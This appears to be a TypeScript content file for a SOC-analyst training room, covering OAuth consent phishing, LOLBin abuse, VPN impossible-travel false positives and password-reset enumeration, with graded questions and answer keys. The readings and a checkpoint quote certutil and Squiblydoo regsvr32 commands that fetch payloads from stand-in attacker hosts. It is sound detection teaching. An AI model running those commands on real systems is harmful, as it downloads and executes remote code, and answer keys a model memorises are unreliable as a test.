        explanation: "The reading states that for Magecart the tell is SRI hash mismatches and unexpected outbound domains, best surfaced through Content-Security-Policy violation reports: the skimmer runs in the customer's browser and never touches the victim's servers. “New outbound connections from the web server” looks in the wrong place: the browser, not the server, posts the card data to the attacker. “WAF alerts for script injection (XSS) payloads” assumes the attacker injects through the store's own forms; here the malicious code arrives inside a third-party vendor's script that the page legitimately loads. “Unreviewed changes to checkout.js in the store's own source repository” is exactly what the reading says stays clean: the script is loaded from the vendor, not owned by the store.",
      },
    },

    // ── Reading 4: Shadow IT + OAuth consent-grant phishing ─────────────────
    {
      type: "reading" as const,
      id: "edge-r4",
      heading: "Shadow IT and OAuth Consent Phishing: Attacks With No Malware At All",
      content:
        "Shadow IT refers to any application, cloud service, or SaaS tool that employees adopt without going through procurement, security review, or IT approval. A marketing team signs up for a free file-conversion tool. A developer connects a personal GitHub repo to a CI/CD SaaS product to save time. None of this is malicious in intent, but every one of these unsanctioned tools is a potential exfiltration path that your DLP, CASB, and monitoring stack were never configured to watch, because nobody told the security team it existed. The tool never appears in the approved-application inventory, so no policy was ever written for it, no API was ever integrated with your SIEM, and no analyst was ever briefed to expect its traffic.\n\n" +
        "OAuth consent-grant phishing (also called an 'illicit consent grant attack') is the technique that has made shadow-IT-style risk deliberately weaponizable, and it is one of the purest examples of an attack with zero malware. The attacker registers a legitimate-looking Microsoft Entra ID (formerly Azure AD) or Google Workspace application (something named 'Quick Doc Viewer' or 'PDF Signer Pro') and sends the target a link to authorize it. Critically, this link goes through Microsoft's or Google's own real, legitimate OAuth consent page. There is no fake login page, no credential harvesting, no password ever typed anywhere but the real identity provider. The user is simply asked to click 'Accept' to grant the app a set of permissions: read email, read contacts, maintain offline access. If the user accepts, the attacker's application receives an OAuth token (valid, signed, and issued by Microsoft or Google itself) that grants ongoing API access to the victim's mailbox without ever needing the victim's password, and critically, without triggering MFA on subsequent access, because the token itself is the credential.\n\n" +
        "Why analysts miss this: every single API call the attacker's app subsequently makes is a completely legitimate, correctly authenticated call to Microsoft Graph or the Google Workspace API, using a token Microsoft or Google itself issued. There is no malware to detect, no C2 domain to block, no suspicious executable, no failed login, and, this is the critical part, no password compromise at all, so credential-based detections (impossible travel on password auth, brute force, spray) never fire. The only event that ever occurred was a user clicking 'Accept' on a real, Microsoft-hosted consent screen, which most security tooling logs as a routine, low-severity administrative event by default.\n\n" +
        "The detection tell: the event to hunt for is 'Consent to application' (or the Google Workspace equivalent) in the identity provider's audit log, cross-referenced against three risk factors: the requested scope includes 'offline_access' (this is what makes the token persist and refresh indefinitely instead of expiring at the end of the browser session. Many legitimate apps request it too, so it matters only next to scopes that don't fit the app's purpose), the application was registered very recently or by an external/unverified publisher, and the requesting user's session at consent time came from a geography or IP the user does not normally use. None of these three signals alone is damning, but 'offline_access' scope plus an unverified publisher plus an unusual login geography together is a near-certain illicit consent grant, and it is entirely detectable from Entra ID audit logs alone: no EDR, no malware sandbox, no network IOC required.",
      codeExample:
        "OAUTH CONSENT PHISHING: THE ENTIRE 'ATTACK' IN ONE EVENT\n" +
        "=============================================================\n" +
        "  User receives email: 'Please review this document, click to open'\n" +
        "  Link goes to: https://login.microsoftonline.com/common/oauth2/...\n" +
        "                (REAL Microsoft domain, nothing to flag as phishing)\n\n" +
        "  Consent screen shows (rendered BY Microsoft, not the attacker):\n" +
        "    'Quick Doc Viewer wants to:\n" +
        "       - Read your mail                        <-- Mail.Read\n" +
        "       - Maintain access to data you gave access to <-- offline_access\n" +
        "       - Read your contacts                    <-- Contacts.Read\n" +
        "     [Cancel]  [Accept]'\n\n" +
        "  User clicks Accept.\n" +
        "  --> Microsoft issues a REAL, VALID OAuth token to the attacker's app.\n" +
        "  --> No password was ever entered on an attacker-controlled page.\n" +
        "  --> No MFA challenge needed for the app's future API calls: \n" +
        "      the token itself IS the ongoing credential.\n\n" +
        "  From this point on, EVERY subsequent event is a normal,\n" +
        "  correctly-authenticated Microsoft Graph API call. There is\n" +
        "  no malware, no C2 traffic, and no failed-login signal.\n" +
        "  (The app's later access IS logged: service-principal\n" +
        "  sign-ins, MailItemsAccessed with its AppId, Graph activity\n" +
        "  logs, but it looks like normal, authorized API traffic.)\n\n" +
        "  EARLIEST AND CHEAPEST DETECTION POINT: the consent grant.\n" +
        "    o365.Operation = 'Consent to application.'\n" +
        "    RequestedScopes CONTAINS 'offline_access'   <-- red flag\n" +
        "    ApplicationDisplayName = unverified / recently registered\n",
    },

    // ── Question 2 ────────────────────────────────────────────────────────
    {
      type: "question" as const,
      id: "edge-q2",
      question:
        "An OAuth consent-grant phishing attack succeeds without the attacker ever obtaining the victim's password and without triggering any MFA challenge on subsequent access. Why does MFA never fire for the attacker's ongoing access to the mailbox?",
      options: [
        "Because the phishing page captured the victim's TOTP seed, so the attacker can generate valid codes whenever the mailbox API requests a second factor",
        "Because the attacker replays the victim's browser session cookie from the consent step, and that cookie stays valid until the account password is next changed",
        "Because the token issued at consent becomes the credential for API access. Each call authenticates with the token itself, so no password or MFA challenge is presented",
        "Because the victim's MFA claim was satisfied at consent time and is cached for the life of the account, so every later sign-in from any app inherits it",
      ],
      answer: 2,
      explanation:
        "Once a user accepts an OAuth consent request, the identity provider issues a signed access/refresh token directly to the requesting application. That token, not a password, is what the attacker's app uses for every subsequent Microsoft Graph or Google Workspace API call. Because no further interactive login occurs, there is no event for MFA to intercept. This is what makes illicit consent grants so dangerous: they sidestep password- and MFA-based defenses entirely, and the only defensible checkpoint is the consent event itself.",
      xp: 25,
    },

    // ── Log Analysis 2: OAuth consent grant to rogue app ────────────────────
    {
      type: "log_analysis" as const,
      id: "edge-la2",
      heading: "Entra ID: A Consent Grant That Never Touches a Password",
      context:
        "The Microsoft 365 Unified Audit Log recorded a routine-looking Entra ID 'Consent to application' event for r.patel@nexacorp.com. No failed logins preceded it. No malware alert exists anywhere in the EDR console for this user's device. The event severity was auto-classified as medium by default policy. Walk through the raw fields to determine whether this deserves escalation.",
      event: oauthConsentEvent,
      questions: [
        {
          question:
            "The data.office365.ExtendedProperties.Value field lists the requested scopes as 'Mail.Read offline_access User.Read Contacts.Read' for an app called 'Quick Doc Viewer'. Which reading of this scope list best explains why the grant deserves escalation?",
          options: [
            "User.Read is the concern: it exposes the user's profile and job title to an outside publisher",
            "The scopes don't fit the app: a doc viewer reading mail and contacts, made persistent by offline_access",
            "offline_access alone is the concern; without it, Mail.Read for a viewer app would be routine",
            "Contacts.Read is the concern: it lets the app send mail as the user to their whole address book",
          ],
          answer: 1,
          explanation:
            "The strongest tell is the mismatch between scopes and purpose: a document viewer has no reason to read the user's mailbox and contacts, and offline_access is what turns that access into a persistent one, a refresh token lets the app keep minting access tokens without the user ever signing in again. “User.Read is the concern” picks the basic sign-in scope almost every app requests. “offline_access alone is the concern” over-weights one scope: many legitimate integrations (calendar sync, chat tools) request it, and Mail.Read on a viewer would be a mismatch with or without it. “Contacts.Read … lets the app send mail as the user” confuses read access with Mail.Send; Contacts.Read only reads the address book.",
          xp: 25,
        },
        {
          question:
            "The data.office365.ApplicationDisplayName is 'Quick Doc Viewer' and the GeoLocation fields show the consent occurred from Latvia. On their own, is either of these facts conclusive proof of a malicious app?",
          options: [
            "Yes: a generic name like this matches the attacker app names the reading describes, so the name settles it",
            "Yes: a consent from a country this user has never used shows the session itself was stolen from them",
            "No: each has innocent explanations; they matter alongside the scopes, publisher status and usual locations",
            "No, and even together they stay weak; without an EDR or malware alert there is nothing to escalate",
          ],
          answer: 2,
          explanation:
            "Neither signal is damning alone: plenty of legitimate apps have generic names, and travel or VPN egress produces foreign locations. The discipline is combining them: a generic, likely unverified app, requesting mail access plus a persistence scope, consented from a location atypical for this user, together moves the event from routine to investigate-now. “A generic name … settles it” treats a naming habit as proof; attackers pick names that sound legitimate precisely because legitimate apps sound like this. “A consent from a country this user has never used shows the session itself was stolen” leaps past the evidence: the reading's attack needs no stolen session, only a click on a real consent screen. “Without an EDR or malware alert there is nothing to escalate” is the exact assumption this room breaks: illicit consent grants involve no malware at all.",
          xp: 25,
        },
      ],
    },

    // ── Analyst Choice 2: OAuth grant that looks benign but is malicious ────
    {
      type: "analyst_choice" as const,
      id: "edge-ac2",
      heading: "Verdict: Routine App Authorization or Illicit Consent Grant?",
      scenario:
        "Two weeks later, a different OAuth consent event appears in the queue: another user, another app. It is structurally identical to the routine app authorizations your users perform dozens of times a month (connecting Slack, Zoom, or a calendar tool to their Microsoft account). No malware alert exists and no failed logins precede it; the user's MFA was satisfied for their normal session, and every request went to legitimate login.microsoftonline.com endpoints. Your enrichment adds three facts: the app's Enterprise Applications entry shows its publisher as unverified, registered in an external tenant two days ago; j.alvarez works from the Madrid office and has no sign-in history outside Spain; and no ticket or request exists for a PDF-signing tool.",
      event: oauthConsentEvent2,
      correct_verdict: "true_positive",
      explanation:
        "Treat this as a true positive, a probable illicit consent grant, and remediate now, even though there is no malware, phishing infrastructure or credential theft. The scope list does not fit the app: a PDF signer has no need to read every file the user can reach (Files.Read.All) or their mailbox (Mail.Read), and offline_access makes that access persist through refresh tokens with no further user interaction. The surrounding facts remove the innocent explanations: an unverified publisher registered two days ago in an external tenant, a consent from Romania for a user with no sign-in history outside Spain, and no request for such a tool. Remediation: revoke the app's consent and remove it in Entra ID (Enterprise Applications), revoke the user's sessions and refresh tokens, and review what it reached while it held the token: MailItemsAccessed and file-access records with this app's ID, and Graph activity logs against its client ID.",
      fp_trap:
        "Because this event uses the exact same Operation name ('Consent to application.') and the exact same schema as the thousands of legitimate, benign SaaS-connection consents your users perform routinely, it is easy to pattern-match it to 'normal noise' and auto-close without reading the scope list. The trap is treating event TYPE as sufficient context: the same event type covers both a user connecting their calendar app and a user handing an attacker persistent mailbox access. You must read the actual requested scopes and app metadata every time, not just recognize the event name.",
      xp: 30,
    },

    // ── Reading 5: LOLBins, impossible-travel FPs, and business logic attacks
    {
      type: "reading" as const,
      id: "edge-r5",
      heading: "Living-off-the-Land, VPN False Positives, and Business-Logic Abuse",
      content:
        "Three more edge cases round out this room, and each one shares a common thread: the raw telemetry looks identical whether the activity is malicious or completely routine. The only way to tell them apart is context that lives outside the log itself.\n\n" +
        "Living-off-the-land binaries (LOLBins) are legitimate, digitally signed Windows utilities (certutil.exe, regsvr32.exe, mshta.exe, rundll32.exe, bitsadmin.exe) that attackers repurpose to download files, execute code, or bypass application whitelisting, because these binaries are trusted by design and rarely blocked. certutil.exe is meant to manage certificates, but 'certutil -urlcache -f http://evil.com/payload.exe payload.exe' downloads a file just as well as any browser. regsvr32.exe is meant to register COM DLLs, but it can also load a remote script via the 'scrobj.dll' technique (T1218.010, sometimes called 'Squiblydoo'). The critical trap for analysts: administrators use these exact same tools for exactly these purposes, constantly, as part of normal deployment work. A regsvr32 call registering an internal reporting DLL from a change-managed deployment script is indistinguishable, at the process-execution level, from an attacker registering a malicious scriptlet: same binary, same event ID, same general shape of command line. The signal an analyst must chase is not 'was regsvr32 used' (that question alone produces overwhelming noise), but whether the DLL/script being registered is internally signed and version-controlled, whether the timing lines up with an approved change ticket, and whether a network connection follows the registration (legitimate local DLL registration makes no outbound call; the Squiblydoo technique specifically does, because it is fetching a remote scriptlet).\n\n" +
        "A rule can fire correctly on real activity that turns out to be authorized: that outcome is a benign true positive, closed by citing the approval. A false positive means the rule misjudged what happened, and mixing the two up invites weakening a detection that works. If authorized work starts a few minutes outside its approved window, record that as a process note for the change board, not as evidence of intrusion.\n\n" +
        "Impossible travel is a classic UEBA/identity detection: a user logs in from Chicago, then twelve minutes later from Dublin, and no commercial flight makes that trip in twelve minutes, so the alert fires as a probable compromised account. But this detection has a well-known, extremely common false-positive source: corporate VPN and cloud-proxy egress. Many enterprises route all remote-worker internet traffic through centralized VPN concentrators or SASE/CASB egress points, and those egress points may sit in a completely different country from the employee. An employee physically in Chicago connects to the corporate VPN, and their outbound traffic egresses from a company-owned pool of IPs in Dublin, because that is where the nearest regional VPN gateway or SASE PoP happens to be. The 'impossible' jump from a Chicago-originated first login (maybe an already-cached mobile session) to a Dublin-sourced second login is not two different people in two countries. It is one person whose traffic legitimately changed apparent origin because of infrastructure, not geography. The detection tell that separates a real account-takeover impossible-travel event from a VPN false positive: check the ASN and organization name behind the second IP. If it resolves to your own company's registered egress ASN or a VPN provider you actually use (not a residential ISP, not an unrelated hosting provider), this is very likely infrastructure, not intrusion. Note that an isProxy-style flag set to true points the other way: it marks a known anonymizing proxy or commercial VPN, which is exactly where attackers hide, so it raises suspicion rather than lowering it. Even a match on your own egress still deserves a quick verify.\n\n" +
        "Business-logic attacks exploit the intended behavior of an application rather than any code vulnerability, which means signature-based and even most anomaly-based network detections never see them, because no single request is malformed or malicious: the abuse is in the pattern of legitimate requests. Password-reset and account-enumeration abuse is the clearest example: a 'forgot password' endpoint that returns a different response time, a different HTTP status code, or a different message ('no account found' vs. 'reset email sent') depending on whether the submitted email address exists in the system, can be automated against a wordlist of thousands of email addresses to enumerate every valid user account in the organization: all through requests that are each, individually, completely well-formed and application-legitimate. No exploit is used; the application is functioning exactly as designed. The detection tell is velocity and pattern at the business-transaction layer rather than the network-request layer: a single source IP submitting hundreds of sequential, distinct email addresses to a password-reset endpoint in a short window, especially when paired with measurable response-time variance between 'user exists' and 'user does not exist' paths, is the signature of enumeration, and it is a signal only visible if you are logging and analyzing the application's own business logic outcomes, not just whether the HTTP request succeeded.",
      codeExample:
        "LOLBIN: SAME COMMAND, TWO COMPLETELY DIFFERENT STORIES\n" +
        "=============================================================\n" +
        "  MALICIOUS (Squiblydoo):\n" +
        "    regsvr32 /s /n /u /i:http://198.51.100.9/payload.sct scrobj.dll\n" +
        "    --> outbound network connection follows immediately\n" +
        "    --> DLL/script is remote, unsigned, never seen before\n\n" +
        "  LEGITIMATE (admin deployment):\n" +
        "    regsvr32.exe /s C:\\AppDeploy\\ReportEngine\\ReportViewerCtl.dll\n" +
        "    --> local file path, internally signed, version-controlled\n" +
        "    --> NO outbound network connection\n" +
        "    --> timestamp falls within an open change-management ticket\n\n" +
        "IMPOSSIBLE TRAVEL: REAL ATTACK vs VPN EGRESS HOP\n" +
        "=============================================================\n" +
        "  REAL ACCOUNT TAKEOVER:\n" +
        "    Login 1: Chicago, residential ISP ASN\n" +
        "    Login 2 (11 min later): Lagos, unrelated hosting-provider ASN\n" +
        "    is_proxy: false | as_org: unrelated / unknown\n\n" +
        "  VPN FALSE POSITIVE:\n" +
        "    Login 1: Chicago, residential/mobile ASN\n" +
        "    Login 2 (11 min later): Dublin, AS64500 (NexaCorp's own registered ASN)\n" +
        "    is_proxy: false | as_org: 'NexaCorp Ltd - Corporate VPN Egress EMEA'\n" +
        "    VPN gateway log: pool nexacorp-vpn-emea-dublin-01  <-- THE TELL\n\n" +
        "BUSINESS LOGIC: PASSWORD RESET ENUMERATION\n" +
        "=============================================================\n" +
        "  212 sequential POSTs to /forgot-password, 212 unique emails\n" +
        "  Every single request: HTTP 200, well-formed, zero WAF rule hits\n" +
        "  THE TELL: response_time_variance\n" +
        "    user_exists     -> ~812ms avg (password hash lookup + email send)\n" +
        "    user_not_exists -> ~94ms avg  (early return, no lookup)\n" +
        "  Variance itself leaks which of the 212 emails are valid accounts.",
      checkpoint: {
        question: "A workstation runs `regsvr32 /s /n /u /i:http://cdn-updates.net/x.sct scrobj.dll`, and an outbound connection follows immediately. According to the reading, what is this?",
        options: [
          "Squiblydoo (T1218.010): regsvr32 loading a remote scriptlet through scrobj.dll",
          "A routine local DLL registration, which is what the /i: switch with an http:// path performs",
          "Dependency confusion: the reading's name for regsvr32 fetching a script from an external host",
          "Business-logic abuse, the reading's category for signed Windows binaries used to download files",
        ],
        answer: 0,
        explanation: "The reading names this specific regsvr32/scrobj.dll remote-scriptlet technique 'Squiblydoo' (T1218.010), distinguishing it from a legitimate local DLL registration, which uses a local file path and makes no outbound connection.",
      },
    },

    // ── Analyst Choice 3: LOLBin regsvr32 that is actually legit admin work ─
    {
      type: "analyst_choice" as const,
      id: "edge-ac3",
      heading: "Verdict: Squiblydoo Attack or Legitimate Admin Deployment?",
      scenario:
        "EDR fires a medium-severity alert on SRV-APP-0044: regsvr32.exe registered a DLL outside the scheduled maintenance window. The technique maps to T1218.010 (System Binary Proxy Execution: Regsvr32), a documented Stealth technique (the tactic formerly called Defense Evasion). regsvr32 is a well-known LOLBin used in the Squiblydoo attack chain. Three lookups are already done: change ticket CHG0041823 (deploy ReportEngine on SRV-APP-0044) has the approved window 2024-11-05 20:00:00 to 22:00:00 UTC; the DLL is signed by 'NexaCorp Internal Engineering'; and a DeviceNetworkEvents query for this regsvr32 process returns no connections. Before escalating this as an intrusion, review every field in the event, not just the alert title.",
      event: lolbinEvent,
      correct_verdict: "benign_true_positive",
      explanation:
        "This is a benign true positive: legitimate administrative work, not Squiblydoo abuse. The detection fired correctly on a real regsvr32 DLL registration; what makes it benign is the authorization behind it. The command line registers a local file path (C:\\AppDeploy\\ReportEngine\\ReportViewerCtl.dll), not a remote scriptlet fetched over the network, and the DeviceNetworkEvents lookup returned nothing, meaning no outbound call followed execution at all, which is the single clearest technical distinction between real regsvr32/scrobj.dll abuse and routine local DLL registration. The DLL is signed by 'NexaCorp Internal Engineering': an internal, known publisher, not an unsigned or externally-sourced binary. The process was launched from a batch script (deploy_report_engine.bat) under an open change-management ticket, CHG0041823, and comparing the event's Timestamp (19:55:03Z) with the start of the change window (20:00Z) shows the command ran only about 5 minutes before its approved window opened, so it was technically outside the window, as the alert says, but by an administrator starting slightly early under a matching open ticket: a process deviation, not evidence of an intrusion. Every one of these facts is independently checkable in the raw event; none of them require trusting the analyst's gut. The correct action is to close this as a benign true positive citing change ticket CHG0041823 (not as a false positive: the rule did not misfire, and labeling it one invites weakening a LOLBin detection that works), but log the 5-minute early-start deviation back to the change-management process as a minor process note, since consistently starting outside approved windows is worth flagging to the change board even when the activity itself is benign.",
      fp_trap:
        "regsvr32.exe is one of the most well-known LOLBins in the MITRE ATT&CK framework, and T1218.010 on an alert is exactly the kind of label that pushes a junior analyst straight to escalation without reading further: 'regsvr32 fired, technique matches a real attack technique, escalate now.' That instinct treats the BINARY as the signal, when the reading in this room already established that the signal is never which binary ran, it's what the binary was told to do and what happened immediately afterward. A local, signed, version-controlled DLL path with no outbound connection and a matching change ticket is the textbook legitimate use of the exact same tool attackers abuse: same binary, same MITRE technique ID, completely different intent, and the raw fields prove it without requiring any assumption.",
      xp: 30,
    },

    // ── Flag ─────────────────────────────────────────────────────────────
    {
      type: "flag" as const,
      id: "edge-f1",
      prompt:
        "The regsvr32 DLL registration on SRV-APP-0044 ran at 19:55:03 UTC on 2024-11-05. The record shown is the change ticket that approved the ReportEngine deployment; it stores its window in UTC. Exactly how many SECONDS before its approved change window opened did the registration actually run? (Enter a number only.)",
      answer: "297",
      hint: "The change record has a planned start and a planned end, and only one of them matters here. Subtract the run time from it, minutes and seconds included.",
      xp: 25,
      event: {
        id: "evt-edge-f1-chg-001",
        ts: "2024-11-04T15:12:40.000Z",
        source: "app_log",
        vendor: "ServiceNow",
        event_type: "policy_modification",
        severity: "low",
        hostname: "itsm.nexacorp.com",
        user_email: "t.mendes@nexacorp.com",
        description: "Change request CHG0041823 moved to Scheduled",
        raw: {
          number: "CHG0041823",
          sys_class_name: "change_request",
          type: "Standard",
          state: "Scheduled",
          approval: "approved",
          short_description: "Deploy ReportEngine on SRV-APP-0044",
          cmdb_ci: "SRV-APP-0044",
          assigned_to: "t.mendes",
          start_date: "2024-11-05 20:00:00",
          end_date: "2024-11-05 22:00:00",
          sys_updated_on: "2024-11-04 15:12:40",
          sys_updated_by: "change.mgr",
        },
      } as TelemetryEvent,
    },

    // ── Analyst Choice 1: VPN impossible-travel false positive ─────────────
    {
      type: "analyst_choice" as const,
      id: "edge-ac1",
      heading: "Verdict: Chicago, Then Dublin, Eleven Minutes Apart",
      scenario:
        "Okta fires an impossible-travel alert for k.oconnell: a successful login from Chicago (198.51.100.230, the previous Okta login, 11 minutes earlier) is followed by a successful login from Dublin, Ireland, a physically impossible trip in that timeframe. The GlobalProtect gateway log shows k.oconnell connected at 08:58 UTC from Chicago to the gateway pool nexacorp-vpn-emea-dublin-01. Before escalating this as a probable account takeover, review the full event, particularly the network and security-context fields.",
      event: impossibleTravelFPEvent,
      correct_verdict: "false_positive",
      explanation:
        "This is a VPN/corporate-egress false positive, not an account takeover. The decisive fields are okta.securityContext.asNumber/asOrg identifying AS64500 'NexaCorp Ltd - Corporate VPN Egress EMEA' (the organization's own registered VPN egress ASN, not a consumer VPN or an unrelated hosting provider), and the GlobalProtect log naming the gateway pool 'nexacorp-vpn-emea-dublin-01': a company-owned VPN gateway. The user connected to the corporate VPN from Chicago, and the session was routed out through the company's EMEA gateway pool in Dublin. There is no credential compromise signal anywhere in the event. The correct action is to close this as a false positive (the rule misfired: it assumes an IP's location is where the user physically is, which a corporate VPN egress breaks, so the fix is to teach the rule the company's own egress ranges) but verify the vpn_gateway_pool value against your organization's known-good VPN infrastructure inventory once, since an attacker could theoretically spoof or ride a similar-looking commercial VPN to hide in this exact blind spot.",
      fp_trap:
        "The alert title says 'impossible travel' and the raw geography genuinely IS impossible for a human traveler. It is tempting to treat the word 'impossible' as inherently high-severity and escalate immediately. But impossible travel detections were built before centralized VPN/SASE egress was common, and they systematically misfire whenever an organization routes remote traffic through geographically distant egress points. Always check the ASN/org name behind the IP (and isProxy, which flags anonymizing proxies) before trusting the geography at face value: the raw distance-over-time math is only meaningful if both IPs represent the user's true physical location.",
      xp: 30,
    },

    // ── Question 3 ────────────────────────────────────────────────────────
    {
      type: "question" as const,
      id: "edge-q3",
      question:
        "A password-reset endpoint returns HTTP 200 for every request regardless of whether the submitted email exists, and no single request is malformed. What makes this endpoint exploitable for account enumeration, and what is the correct detection layer to catch it?",
      options: [
        "Enumeration needs differing status codes or error text per case; with a uniform HTTP 200 there is no distinguishing signal, so the endpoint is not meaningfully exploitable",
        "Response-time variance between the 'user exists' and 'user does not exist' paths leaks validity; detect it with application-layer monitoring of timing and per-source request velocity",
        "Response body length differs slightly between the two paths; the right detection layer is a WAF managed signature for credential-stuffing patterns on the reset URL",
        "Unknown emails return 200 through a misconfigured redirect that exposes valid users; the right detection layer is a WAF rule blocking repeated POSTs once a source passes the rate limit",
      ],
      answer: 1,
      explanation:
        "Business-logic attacks like account enumeration exploit legitimate application behavior rather than a code flaw a WAF signature would catch. Here, the side channel is response-time variance: a real lookup-and-send-email path takes measurably longer than an early-return 'no such user' path. Detecting this requires monitoring at the business-transaction layer (velocity of distinct emails submitted per source IP, and timing variance across responses) because every individual HTTP request is syntactically and semantically valid.",
      xp: 25,
    },

    // ── Analyst Choice 4: password-reset enumeration with no WAF hit ────────
    {
      type: "analyst_choice" as const,
      id: "edge-ac4",
      heading: "Verdict: Routine Password-Reset Traffic or Directory Enumeration?",
      scenario:
        "Cloudflare logged 212 requests to the password-reset endpoint from a single source IP over a short window; one of them is shown below (Logpush http_requests). Security Analytics adds the picture across the batch: no WAF managed rule matched, the rate-limiting rule (100 requests/min) never fired because the source peaked at 42 requests/min, every request returned HTTP 200, 212 distinct email addresses were submitted, and origin timing splits in two: requests for registered emails average 812 ms, unregistered ones 94 ms. Nothing here tripped a signature, and the traffic never exceeded the rate limit. Decide whether this deserves escalation.",
      event: passwordResetAbuseEvent,
      correct_verdict: "true_positive",
      explanation:
        "This is a true positive: a business-logic account-enumeration attack (T1589.002) that was specifically engineered to stay under every threshold-based control in front of it. The tell is not in any single request, since each one is individually well-formed and returns a normal-looking 200. It is in the pattern across the batch. 212 distinct emails submitted sequentially from one source, combined with origin timing that averages 812 ms for registered emails against 94 ms for unregistered ones, means the response timing itself leaks which of those 212 email addresses correspond to real accounts, regardless of the HTTP status code being identical across all of them. The user-agent (python-requests/2.31.0) confirms this traffic is scripted rather than a real user's browser. The bot score of 4 passing unchallenged and the absence of a triggered WAF rule are exactly what this room's reading predicted: signature and rate-based defenses were never designed to see a business-logic side channel, because no individual request is malformed or rate-abusive enough to cross their thresholds. The correct action is to escalate: block the source IP, alert the application owner to add response-time normalization (e.g., always perform a dummy hash lookup even on the not-found path) and a per-source velocity limit specifically on the reset endpoint's business outcome (not just raw request count), and check whether any of the accounts the timing marks as valid (the slow, ~812 ms responses) were subsequently targeted for credential stuffing or spray.",
      fp_trap:
        "A WAF attack score of 86 (clean), zero WAF rule hits, no security action and a request rate under the configured limit read, at a glance, like a fully clean event: several separate controls all said 'nothing to see here,' which makes it tempting to close this without ever looking at the batch-level timing and distinct-email counts. The trap is trusting network/WAF-layer verdicts for an attack that was never a network-layer attack in the first place. This room's reading was explicit that business-logic abuse exploits an application functioning exactly as designed, so the WAF, rate limiter, and bot score can all legitimately report 'normal' while the application's own response-timing side channel is actively leaking your user directory. The only place this attack is visible is in the business-outcome fields (unique emails attempted, response-time variance), never in the WAF verdict fields.",
      xp: 30,
    },

    // ── Reading 6: Wrap-up / analyst playbook for edge cases ───────────────
    {
      type: "reading" as const,
      id: "edge-r6",
      heading: "Building an Analyst Instinct for the Cases That Don't Look Like Attacks",
      content:
        "Every scenario in this room was chosen to break a specific, common analyst assumption. Supply-chain and dependency-confusion attacks break the assumption that 'a trusted parent process means trusted behavior.' Low-and-slow insider theft breaks the assumption that 'a threshold not being crossed means nothing to investigate.' Magecart and MSP compromise break the assumption that 'if my own logs are clean, my environment is clean': the compromise can live entirely in a third party you depend on but do not control. Shadow IT and OAuth consent phishing break the assumption that 'no malware and no credential theft means no incident'. Modern cloud attacks increasingly need neither. VPN-driven impossible-travel false positives break the assumption that 'geography math never lies'. Infrastructure can make two logins from one honest person look like two different people. LOLBins break the assumption that 'the tool used tells you the intent': the exact same binary, same command shape, is routine on Tuesday's change ticket and malicious on Wednesday's intrusion. Business-logic abuse breaks the assumption that 'well-formed requests are safe requests': an attacker doesn't need to break your application if your application's own designed behavior leaks the information they want.\n\n" +
        "The common thread across all seven cases is this: none of them can be reliably resolved by looking at a single event type or a single threshold. Each one requires either cross-referencing a secondary field (scope requested, ASN/proxy status, package registry source), or building a trend across many events (consecutive days of elevated activity, request velocity from one source, response-time variance across a batch), or reasoning about context the log itself does not explicitly encode (was there a change ticket, is this resource relevant to this user's role, is this app's function consistent with the permissions it is asking for).\n\n" +
        "A practical habit to carry forward: whenever you triage an alert that resolves quickly because it 'looks like normal noise,' pause and ask the specific question this room has repeated in every scenario: 'what would the malicious version of this exact same event look like, and which field would be different?' If you cannot answer that question, you have not actually ruled out the edge case; you have only pattern-matched against the common case. That one habit is what separates an analyst who catches these attacks from one who closes the ticket and moves on.",
      codeExample:
        "THE ONE QUESTION THAT CATCHES EVERY CASE IN THIS ROOM\n" +
        "=============================================================\n" +
        "  Before closing ANY alert as routine, ask:\n\n" +
        "  'What would the MALICIOUS version of this exact same event\n" +
        "   look like, and which single field would be different?'\n\n" +
        "  Supply chain:        registry source + inline-eval command line\n" +
        "  Insider low-and-slow: consecutive elevated days, not single session\n" +
        "  Magecart/MSP:         behavioral deviation within a trusted channel\n" +
        "  OAuth consent:        offline_access scope + publisher verification\n" +
        "  Impossible travel:    ASN/org behind the 'impossible' IP\n" +
        "  LOLBin:                outbound connection + file signing/versioning\n" +
        "  Business logic:        response-time variance + request velocity\n\n" +
        "  If you can't answer it, you haven't ruled out the edge case: \n" +
        "  you've only pattern-matched against the common case.",
    },
    // ── Matching ─────────────────────────────────────────────────────────
    {
      type: "matching" as const,
      id: "edge-m1",
      heading: "Match Each Edge-Case Attack to the Field or Signal That Actually Catches It",
      instructions:
        "Each of these attacks is specifically designed to look routine. Match the attack on the left to the single detection tell on the right that most reliably separates it from normal, benign activity.",
      pairs: [
        {
          id: "dep-confusion",
          left: "Dependency confusion (malicious npm/pip package)",
          right: "Package name matches an internal-only naming convention but resolves from the PUBLIC registry, combined with an inline-eval command spawning a network download",
        },
        {
          id: "insider-lowslow",
          left: "Insider low-and-slow data theft",
          right: "Sustained multi-week deviation from the user's personal download baseline, even though no single session crosses a DLP threshold",
        },
        {
          id: "magecart",
          left: "Magecart-style third-party script injection",
          right: "Unexpected new outbound POST destination from a checkout page, visible in Content-Security-Policy violation reports rather than server-side logs",
        },
        {
          id: "oauth-phish",
          left: "OAuth consent-grant phishing",
          right: "The requested scope list includes offline_access from a generic, unverified application: the earliest and cheapest point to detect the attack chain",
        },
        {
          id: "impossible-travel",
          left: "Impossible-travel false positive",
          right: "The second login's IP resolves to the company's own VPN egress ASN (asOrg names NexaCorp's VPN egress), rather than an unrelated hosting or residential ASN",
        },
        {
          id: "lolbin",
          left: "LOLBin abuse (regsvr32/certutil)",
          right: "An outbound network connection immediately follows the binary's execution, and the target file/script is remote or unsigned rather than a local, version-controlled artifact",
        },
        {
          id: "bizlogic",
          left: "Password-reset / account enumeration",
          right: "Response-time variance between the 'account exists' and 'account does not exist' code paths, observed across many sequential requests from one source",
        },
      ],
      explanation:
        "Every edge case in this room shares the same structural trick: the individual event, viewed in isolation, is indistinguishable from something benign. What separates a true positive from noise is always a specific contextual field or a cross-event pattern, never the event type alone. Train yourself to ask 'what field would look different if this were the malicious version of this exact same event?' before triaging any of these categories.",
      xp: 35,
    },

  ],
};

export default [edgeCaseRoom];
